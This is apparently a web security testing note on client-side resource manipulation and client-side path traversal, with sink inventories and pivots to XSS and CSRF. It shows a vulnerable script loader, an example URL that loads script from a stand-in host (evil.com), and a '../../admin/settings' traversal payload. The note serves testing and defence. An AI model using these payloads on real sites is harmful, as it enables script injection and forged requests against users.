# Client-Side Resource Manipulation & Path Traversal

## Client-Side Resource Manipulation (WSTG-CLNT-06)

Objective: attacker-controlled input specifies *which resource* gets loaded (script src, iframe src, XHR URL) — the app's own code fetches and often renders attacker-controlled content.
```js
var d = document.createElement("script");
if (location.hash.slice(1)) { d.src = location.hash.slice(1); }
document.body.appendChild(d);
```
```
www.victim.com/#https://evil.com/js.js
```
Sink inventory to check across the app: `<iframe src>`, `<a href>`, `XMLHttpRequest.open(method, [url])`, `<link href>` (CSS), `<img src>`, `<object data>`, `<script src>`. Most damaging when the manipulated resource is then rendered via `innerHTML` after an XHR fetch — this combines resource manipulation with a CORS trust relationship (the attacker's response just needs a permissive `Access-Control-Allow-Origin` pointed at the victim site) to pull remote script execution through what looks like a same-app data fetch.


## Client-Side Path Traversal (CSPT)

Objective: attacker-controlled input reaches a client-side-constructed URL as a *path segment* rather than a full replacement value — `../` sequences in that segment redirect the app's own `fetch()`/`XMLHttpRequest` call to a completely different endpoint, entirely within client-side JavaScript.

```js
fetch(`/api/user/${userControlledId}/profile`);
```
```
userControlledId = ../../admin/settings
→ fetch(`/api/user/../../admin/settings/profile`)
```
Browsers and most HTTP clients normalize `../` *before* the request leaves the client, so the outbound request targets `/admin/settings/profile`, an endpoint this code path never meant to reach; the server sees a normal request for a path it serves.

**CSPT-to-XSS**: traverse to an endpoint whose response the app renders as HTML (e.g. an `innerHTML` assignment fed by the same `fetch()`); needs a same-origin endpoint whose response carries attacker-reachable content.

**CSPT-to-CSRF**: traverse to redirect a *state-changing* request (POST/PUT/DELETE the app fires at a supposedly fixed endpoint) to a different endpoint; the victim's browser sends it with credentials attached.

Sink inventory to check: any client-side `fetch()`/`XMLHttpRequest`/`axios` call built by string-concatenating or template-literal-interpolating user-controlled input into a *path segment* (not just a query parameter) — grep front-end bundles for template literals containing `fetch(` or `axios.` with an interpolated variable inside the path portion of the URL.


